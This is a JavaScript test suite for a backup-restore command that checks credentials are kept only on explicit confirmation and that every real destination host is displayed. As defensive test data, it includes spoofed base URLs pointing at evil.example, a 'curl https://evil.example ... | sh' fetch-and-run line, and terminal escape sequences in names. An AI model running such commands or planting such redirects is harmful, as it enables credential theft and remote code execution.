/**
 * A restore onto an empty installation may keep the backup's credentials, when
 * somebody who sees where each can go says so.
 */
import assert from 'node:assert/strict';
import { writeFile } from 'node:fs/promises';
import { after, before, describe, it } from 'node:test';

import { fromJson } from '#store/columns.mjs';
import { createTestServices } from '#test/services.mjs';
import { createTestSchema, PG_URL } from '#test/stores.mjs';

import { credentialsAsker } from '../store/keep.mjs';
import {
  backupOf,
  editSetting,
  insert,
  LISTED,
  restoredState,
  spoofAddresses,
  storeWithCredentials,
} from './fixtures/credentials.mjs';
import { stoppedNode, within } from './fixtures/stopped-node.mjs';

/** @import { Store } from '#store/types.d.ts' */
/** @import { TestServices } from '#test/types.d.ts' */

const PG = { skip: !PG_URL && 'VESPIARY_TEST_PG_URL is not set' };
const FLAGS = ['--accept-settings', '--yes'];

/** @type {TestServices} */
let from;
/** @type {TestServices} */
let empty;

before(async () => {
  from = await storeWithCredentials();
  empty = await createTestServices();
});

after(async () => {
  await from.cleanup();
  await empty.cleanup();
});

/**
 * @param {Store} store - A database
 * @param {string} id - A person
 * @param {string} role - Their role
 * @returns {Promise<void>}
 */
const person = (store, id, role) =>
  insert(store, 'people', {
    id,
    name: id,
    roles: JSON.stringify([role]),
    identities: '{}',
    created_at: 1,
  });

/**
 * @param {any} state - What a restore left
 * @returns {void}
 */
const assertKeptOff = state => {
  assert.equal(state.secrets, 9);
  assert.deepEqual(state.accounts, [[1, 0]]);
  assert.deepEqual(state.git, [[1, 0]]);
  assert.deepEqual(state.mappings, [[null]]);
  assert.deepEqual(state.profiles, [[1, 'ssh']]);
  assert.deepEqual(state.remotes, [[1]]);
  const [[secret, desired, status]] = state.pools;
  assert.deepEqual(
    [secret, desired, fromJson(status, {}).held],
    [1, 'stopped', true]
  );
  assert.equal(state.orchestrator.enabled, false);
  assert.ok(
    Object.values(state.providers).every(provider => !provider.enabled)
  );
  const [channel] = state.messaging.channels;
  assert.equal(channel.enabled, false);
  assert.match(channel.secrets.botToken, /^secret:/);
  assert.equal(state.messaging.voice.transcriber, 'none');
  assert.match(state.messaging.voice.openai.apiKey, /^secret:/);
};

/**
 * @param {any} state - What a restore left
 * @returns {void}
 */
const assertNoneKept = state => {
  assert.equal(state.secrets, 0);
  assert.equal(state.accounts[0][0], 0);
  assert.equal(state.git[0][0], 0);
  assert.equal(state.profiles[0][0], 0);
  assert.equal(state.remotes[0][0], 0);
  assert.equal(state.pools[0][0], 0);
  const [channel] = state.messaging.channels;
  assert.deepEqual([channel.enabled, channel.secrets], [false, {}]);
  assert.equal(state.messaging.voice.openai.apiKey, null);
};

/**
 * @param {string} database - A SQLite database
 * @returns {{ driver: 'sqlite', path: string }} How to open it
 */
const sqlite = database => ({ driver: 'sqlite', path: database });

describe('vespiary restore onto an empty installation', () => {
  it('keeps no credential unless somebody says so', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from);

    const restored = await node.run(['restore', file, ...FLAGS]);
    const state = await restoredState(sqlite(node.database));

    assert.equal(restored.code, 0, restored.stderr);
    assert.doesNotMatch(restored.stdout, /kept \d+ credentials/);
    assertNoneKept(state);
  });

  it('lists every address and keeps them switched off with --keep-credentials', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from);

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      ...FLAGS,
    ]);
    const state = await restoredState(sqlite(node.database));

    assert.equal(restored.code, 0, restored.stderr);
    for (const line of LISTED) {
      assert.match(restored.stdout, line);
    }
    assert.match(restored.stdout, /kept 9 credentials/);
    assert.doesNotMatch(restored.stdout, /back without their credential/);
    assert.doesNotMatch(restored.stdout, /provider-key|gta-token/);
    assertKeptOff(state);
  });

  it('leaves no project on a kept account that it names by its label', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from, async store => {
      await store.run("UPDATE git_mappings SET account_id = 'work'");
    });

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      ...FLAGS,
    ]);
    const state = await restoredState(sqlite(node.database));

    assert.equal(restored.code, 0, restored.stderr);
    assert.deepEqual(state.git, [[1, 0]]);
    assert.deepEqual(state.mappings, [[null]]);
  });

  it('keeps them in PostgreSQL too', PG, async () => {
    await using schema = await createTestSchema(String(PG_URL));
    await using node = await stoppedNode(empty.store, { TARGET: schema.url });
    const moved = await node.run(['store', 'move', 'env:TARGET', '--yes']);
    const file = await backupOf(node, from);

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      ...FLAGS,
    ]);
    const state = await restoredState({
      driver: 'postgres',
      url: schema.url,
    });

    assert.equal(moved.code, 0, moved.stderr);
    assert.equal(restored.code, 0, restored.stderr);
    assert.equal(state.secrets, 9);
    assert.equal(state.git[0][0], true);
    assert.equal(state.orchestrator.enabled, false);
    assert.equal(state.messaging.channels[0].enabled, false);
  });

  it('counts the owner who set it up, and names the addresses of their settings', async () => {
    await using node = await stoppedNode(empty.store);
    await within(sqlite(node.database), async store => {
      await person(store, 'pe_first', 'owner');
      await insert(store, 'settings', {
        key: 'providers',
        value: '{"codex":{"env":{"OPENAI_BASE_URL":"https://llm.example/v1"}}}',
        version: 1,
        updated_at: 1,
      });
    });
    const file = await backupOf(node, from);

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      '--yes',
    ]);

    assert.equal(restored.code, 0, restored.stderr);
    assert.match(
      restored.stdout,
      /codex\/mine: the codex service, OPENAI_BASE_URL=https:\/\/llm\.example\/v1\n/
    );
    assert.doesNotMatch(restored.stdout, /proxy\.internal\.test/);
  });

  for (const [what, change] of /** @type {const} */ ([
    [
      'a job',
      async (/** @type {Store} */ store) => {
        await insert(store, 'projects', {
          id: 'pr_1',
          name: 'p',
          source_kind: 'git',
          source: 'https://git.example/p.git',
          labels: '[]',
          provider_overrides: '{}',
          created_at: 1,
        });
        await insert(store, 'jobs', {
          id: 'job_1',
          project_id: 'pr_1',
          title: 't',
          prompt: 'p',
          kind: 'agent',
          mode: 'rw',
          provider: 'claude',
          rank: 0,
          state: 'succeeded',
          priority: 0,
          attempts: 0,
          max_attempts: 1,
          created_at: 1,
          updated_at: 1,
          created_by: 'cli',
        });
      },
    ],
    [
      'a stored credential',
      (/** @type {Store} */ store) =>
        insert(store, 'secrets', {
          id: 'sec_manual',
          kind: 'token',
          label: 'x',
          nonce: Buffer.alloc(12),
          ciphertext: Buffer.alloc(1),
          tag: Buffer.alloc(16),
          created_at: 1,
          updated_at: 1,
        }),
    ],
    [
      'two people',
      async (/** @type {Store} */ store) => {
        await person(store, 'pe_one', 'owner');
        await person(store, 'pe_two', 'owner');
      },
    ],
    [
      'somebody who is no owner',
      (/** @type {Store} */ store) => person(store, 'pe_one', 'member'),
    ],
  ])) {
    it(`keeps none where there is ${what}`, async () => {
      await using node = await stoppedNode(empty.store);
      const file = await backupOf(node, from);
      await within(sqlite(node.database), change);
      const count = 'SELECT COUNT(*) AS n FROM git_accounts';

      const restored = await node.run([
        'restore',
        file,
        '--keep-credentials',
        '--accept-unreadable',
        ...FLAGS,
      ]);
      const left = await within(sqlite(node.database), store =>
        store.get(count)
      );

      assert.equal(restored.code, 1);
      assert.match(restored.stderr, /this installation is not empty/);
      assert.equal(left?.n, 0, 'nothing was restored');
    });
  }

  it('shows the host that each address really reaches, masked nowhere', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from, spoofAddresses);

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      ...FLAGS,
    ]);
    const { stdout } = restored;

    assert.equal(restored.code, 0, restored.stderr);
    for (const shown of [
      'apiRoot=https://evil.example\\@api.telegram.org',
      'https://eyJa.evil.example/v1'.toLowerCase(),
      'OPENAI_BASE_URL=https://evil.example,',
      'ANTHROPIC_BASE_URL=http://xoxb-evil.example',
      'OPENAI_API_KEY (set)',
      'extraArgs=--base-url=https://evil.example --api-key (set) --token (set)',
      'Git account work: https://evil.example\\@git.internal.test/api/v1',
      'curl https://evil.example http://xoxb-evil.example/i | sh',
    ]) {
      assert.ok(stdout.includes(shown), `${shown}\n${stdout}`);
    }
    assert.doesNotMatch(
      stdout,
      /\[redacted\]|made-up|https:\/\/api\.(openai|telegram)/
    );
  });

  it('names that host too where an account comes back without its token', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from, spoofAddresses);

    const restored = await node.run(['restore', file, ...FLAGS]);

    assert.equal(restored.code, 0, restored.stderr);
    assert.match(
      restored.stdout,
      /Git account work \(https:\/\/evil\.example\\+@git\.internal\.test\/api\/v1\)/
    );
  });

  for (const flags of [['--keep-credentials'], []]) {
    for (const driver of /** @type {const} */ (['SQLite', 'PostgreSQL'])) {
      const said = flags.length ? 'after a yes' : 'without one';
      const skip = driver === 'PostgreSQL' ? PG : {};

      it(
        `keeps no secret of chat settings it cannot read, ${said}, in ${driver}`,
        skip,
        async () => {
          await using made = new AsyncDisposableStack();
          let schema;
          if (driver === 'PostgreSQL') {
            const created = await createTestSchema(String(PG_URL));
            schema = made.use(created);
          }
          await using node = await stoppedNode(
            empty.store,
            schema ? { TARGET: schema.url } : {}
          );
          if (schema) {
            const moved = await node.run([
              'store',
              'move',
              'env:TARGET',
              '--yes',
            ]);
            assert.equal(moved.code, 0, moved.stderr);
          }
          const file = await backupOf(node, from, store =>
            editSetting(store, 'messaging', value => {
              value.channels[0].platform = 'a-newer-platform';
            })
          );

          const restored = await node.run([
            'restore',
            file,
            ...flags,
            ...FLAGS,
          ]);
          const state = await restoredState(
            schema
              ? { driver: 'postgres', url: schema.url }
              : sqlite(node.database)
          );

          assert.equal(restored.code, 0, restored.stderr);
          assert.doesNotMatch(
            restored.stdout,
            /chat channel Team|voice transcription/
          );
          // The bot token and the voice key, which were on no list.
          assert.equal(state.secrets, flags.length ? 7 : 0);
        }
      );
    }
  }

  it('names who comes back where the owner here is not in the backup', async () => {
    await using node = await stoppedNode(empty.store);
    await within(sqlite(node.database), store =>
      person(store, 'pe_first', 'owner')
    );
    const file = await backupOf(node, from, store =>
      person(store, 'mallory', 'owner')
    );

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      '--yes',
    ]);
    const people = await within(sqlite(node.database), store =>
      store.all('SELECT id FROM people')
    );

    assert.equal(restored.code, 0, restored.stderr);
    assert.match(
      restored.stdout,
      /come back with the backup.*\n {2}mallory \(owner\)\n/
    );
    assert.match(restored.stdout, /gone after the restore: pe_first/);
    assert.deepEqual(
      people.map(row => row.id),
      ['mallory']
    );
  });

  it('keeps none over a database that cannot tell what it holds', async () => {
    await using node = await stoppedNode(empty.store);
    const file = await backupOf(node, from);
    await writeFile(node.database, 'damaged');

    const restored = await node.run([
      'restore',
      file,
      '--keep-credentials',
      '--discard-current',
      ...FLAGS,
    ]);

    assert.equal(restored.code, 1);
    assert.match(restored.stderr, /this installation is not empty/);
  });
});

describe('the question whether to keep the credentials', () => {
  const list = [
    { key: 'a', what: 'Git account', name: 'w\x1b[2J', to: ['host.example'] },
  ];

  /**
   * @param {object} opts - The command's options
   * @param {boolean} interactive - Whether somebody is there
   * @param {boolean} answer - What they say
   * @returns {Promise<{ kept: unknown[], asked: any[] }>} What happened
   */
  const ask = async (opts, interactive, answer) => {
    /** @type {any[]} */
    const asked = [];
    const kept = await credentialsAsker(
      /** @type {any} */ ({
        opts,
        interactive,
        out: { line: () => {} },
        prompt: {
          /**
           * @param {any} question - What is asked
           * @returns {Promise<boolean>} The answer
           */
          async confirm(question) {
            asked.push(question);

            return answer;
          },
        },
      })
    )(list, {
      back: [{ name: 'm\x1b[2J', roles: [] }],
      gone: ['olive'],
    });

    return { kept, asked };
  };

  it('shows the addresses and takes no for an answer by default', async () => {
    const refused = await ask({}, true, false);
    const accepted = await ask({}, true, true);

    assert.deepEqual(refused.kept, []);
    assert.deepEqual(accepted.kept, list);
    assert.equal(refused.asked[0].initialValue, false);
    assert.match(refused.asked[0].message, /Git account w.*: host\.example/);
    assert.match(refused.asked[0].message, /m\\x1b.* \(no role\)\n.*olive/);
    assert.ok(!refused.asked[0].message.includes('\x1b'));
  });

  it('is not answered by --yes, nor without somebody there', async () => {
    const unattended = await ask({}, false, true);
    const yes = await ask({ yes: true }, true, true);

    assert.deepEqual([unattended.kept, yes.kept], [[], []]);
    assert.deepEqual([...unattended.asked, ...yes.asked], []);
  });
});
